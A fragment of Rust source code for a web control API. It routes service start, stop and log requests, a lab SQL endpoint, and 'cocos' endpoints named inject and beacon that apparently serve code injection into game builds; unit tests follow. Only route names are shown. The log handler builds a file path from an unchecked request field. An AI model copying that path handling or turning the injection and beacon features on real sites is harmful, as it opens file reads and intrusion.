            ("ok", json::b(ok)),
            ("action", json::s(action)),
            ("message", json::s(message)),
            ("status", status()),
        ]),
    )
}

fn with_status(code: u16, action: &str, ok: bool, output: String) -> (u16, J) {
    (
        code,
        json::o(vec![
            ("ok", json::b(ok)),
            ("action", json::s(action)),
            ("output", json::s(output)),
            ("status", status()),
        ]),
    )
}

/// Route table for `/api/web/*`.
pub fn route(method: &str, path: &str, body: &J) -> Option<(u16, J)> {
    match (method, path) {
        ("GET", "/api/web/status") => Some((200, status())),
        ("GET", "/api/web/logs") => {
            let name = body
                .get("name")
                .and_then(|value| value.as_str())
                .unwrap_or("lab");
            let tail = body
                .get("tail")
                .and_then(|value| value.as_u64())
                .unwrap_or(80) as usize;
            let file = logs_dir().join(format!("{name}.log"));
            if !file.is_file() {
                return Some(reply(404, "logs", &format!("no {}", file.display()), false));
            }
            let text = tail_lines(&file, tail.min(2000));
            Some((
                200,
                json::o(vec![
                    ("ok", json::b(true)),
                    ("action", json::s("logs")),
                    ("name", json::s(name)),
                    ("tail", json::n(text.lines().count() as f64)),
                    ("text", json::s(text)),
                ]),
            ))
        }
        ("POST", "/api/web/start") => {
            let (ok, output) = run_script("start");
            Some(with_status(if ok { 200 } else { 503 }, "start", ok, output))
        }
        ("POST", "/api/web/stop") => {
            let (ok, output) = run_script("stop");
            Some(with_status(if ok { 200 } else { 503 }, "stop", ok, output))
        }
        ("POST", "/api/web/restart") => {
            let (ok, output) = run_script("restart");
            Some(with_status(
                if ok { 200 } else { 503 },
                "restart",
                ok,
                output,
            ))
        }
        ("POST", "/api/web/reload") => {
            let (ok, output) = run_script("reload");
            Some(with_status(
                if ok { 200 } else { 503 },
                "reload",
                ok,
                output,
            ))
        }
        ("POST", "/api/web/lab/start") => Some(lab_start()),
        ("POST", "/api/web/lab/stop") => Some(lab_stop()),
        ("POST", "/api/web/lab/restart") => {
            let (_, _) = lab_stop();
            Some(lab_start())
        }
        ("POST", "/api/web/lab/reset") => Some(lab_reset()),
        ("POST", "/api/web/lab/sql") => Some(lab_sql(body)),
        ("GET", "/api/web/cocos/status") => Some((200, cocos_status())),
        ("POST", "/api/web/cocos/inspect") => Some(cocos_inspect(body)),
        ("POST", "/api/web/cocos/inject") => Some(cocos_inject(body)),
        ("POST", "/api/web/cocos/reset") => Some(cocos_reset()),
        ("POST", "/api/web/cocos/bundle") => Some(cocos_bundle(body)),
        ("POST", "/api/web/cocos/beacon") => Some(cocos_beacon(body)),
        ("GET", "/api/web/cocos/beacon") => Some((200, cocos_beacons())),
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn pid_alive_sees_this_process_and_not_an_unused_pid() {
        assert!(pid_alive(std::process::id()));
        assert!(!pid_alive(4_000_000_000));
    }

    #[test]
    fn tail_lines_keeps_the_last_lines() {
        let path = std::env::temp_dir().join(format!("roma-web-tail-{}", std::process::id()));
        fs::write(&path, "a\nb\nc\nd\n").expect("write");
        assert_eq!(tail_lines(&path, 2), "c\nd");
        assert_eq!(tail_lines(&path, 99), "a\nb\nc\nd");
        let _ = fs::remove_file(&path);
    }

    #[test]
    fn settings_url_normalizes_build_targets() {
        assert_eq!(
            settings_url("https://example.test/game/"),
            "https://example.test/game/src/settings.json"
        );
        assert_eq!(
            settings_url("https://example.test/game/index.html"),
            "https://example.test/game/src/settings.json"
        );
        assert_eq!(
            settings_url("https://example.test/game/src/settings.json?x=1"),
            "https://example.test/game/src/settings.json"
        );
        assert_eq!(
            build_root("https://example.test/game/src/settings.json"),
            "https://example.test/game"
        );
    }

    #[test]
    fn status_has_the_four_tiers() {
        let doc = status();
        for key in ["nginx", "lab", "gateway", "service"] {
            assert!(doc.get(key).is_some(), "missing {key}");
        }
    }
}
